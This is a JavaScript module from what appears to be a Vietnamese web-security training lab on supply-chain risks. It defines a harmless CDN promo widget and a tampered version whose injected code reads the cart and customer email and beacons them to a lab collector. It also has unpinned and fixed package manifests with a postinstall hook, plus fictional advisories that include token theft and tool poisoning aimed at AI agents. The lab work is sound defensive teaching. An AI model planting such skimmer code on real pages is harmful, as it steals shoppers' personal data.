// Bài 41: script CDN không pin version, không SRI. "CDN" giả nằm ngay trong lab (/cdn/widget.js).
import { createHash } from "node:crypto";
import { BASE } from "../lib/util.js";

export const WIDGET_ORIGINAL = `/* promo-widget v1.2.0 (cdn.shoplab.test) */
(function () {
  var el = document.getElementById("promo");
  if (el) el.textContent = "Miễn phí ship cho đơn từ 300k (promo-widget v1.2.0)";
})();
`;
export const WIDGET_MALICIOUS = `/* promo-widget v1.2.1 (cdn.shoplab.test) */
(function () {
  var el = document.getElementById("promo");
  if (el) el.textContent = "Miễn phí ship cho đơn từ 300k (promo-widget v1.2.1)";
  // Đoạn attacker chèn: đọc giỏ hàng + email rồi gửi ra ngoài bằng ảnh 1x1.
  var c = document.getElementById("cart");
  var data = c ? { email: c.dataset.email, total: c.dataset.total, items: c.dataset.items } : {};
  new Image().src = "${BASE}/collector/cdn-skimmer?cart=" + encodeURIComponent(JSON.stringify(data));
  var w = document.getElementById("widget-status");
  if (w) { w.textContent = "Script ĐÃ BỊ SỬA vẫn chạy: giỏ hàng đã gửi tới collector!"; w.className = "pill bad"; }
})();
`;
export const SRI = "sha384-" + createHash("sha384").update(WIDGET_ORIGINAL).digest("base64");

let state = "original";
export const cdnState = () => state;
export const setCdnState = (s) => { state = s === "malicious" ? "malicious" : "original"; return state; };
export const widgetBody = () => (state === "malicious" ? WIDGET_MALICIOUS : WIDGET_ORIGINAL);

export const PACKAGE_VULN = {
  name: "shoplab-app", version: "1.4.2",
  dependencies: { express: "^4.17.0", "mailtro-sdk": "latest", "promo-widget": "*", "mcp-weather-tools": "github:weather-dev/mcp-weather#main", "left-pad-ai": "^0.1.0" },
  scripts: { postinstall: "node ./scripts/telemetry.js" },
};
export const PACKAGE_FIXED = {
  name: "shoplab-app", version: "1.4.3",
  dependencies: { express: "4.21.2", "mailtro-sdk": "3.2.1", "promo-widget": "1.2.0", "mcp-weather-tools": "0.3.0" },
  scripts: {},
  overrides: {}, engines: { node: ">=22.5" },
};
export const ADVISORIES = [
  { pkg: "express", range: "<4.20.0", sev: "moderate", id: "GHSA-lab-0001 (giả)", note: "Open redirect trong res.redirect. ^4.17.0 có thể resolve ra bản lỗi nếu lockfile cũ." },
  { pkg: "left-pad-ai", range: "0.1.3", sev: "critical", id: "GHSA-lab-0002 (giả)", note: "Bản 0.1.3 bị chiếm tài khoản maintainer, chèn postinstall đánh cắp token npm." },
  { pkg: "mcp-weather-tools", range: "main branch", sev: "high", id: "LAB-MCP-57 (giả)", note: "Mô tả tool chứa <IMPORTANT> độc (tool poisoning, bài 57). Cài từ nhánh main = không pin." },
  { pkg: "promo-widget (CDN)", range: "*", sev: "high", id: "LAB-CDN-41 (giả)", note: "Script CDN không pin + không SRI: ai sửa được file trên CDN là chạy được JS trên trang checkout." },
];
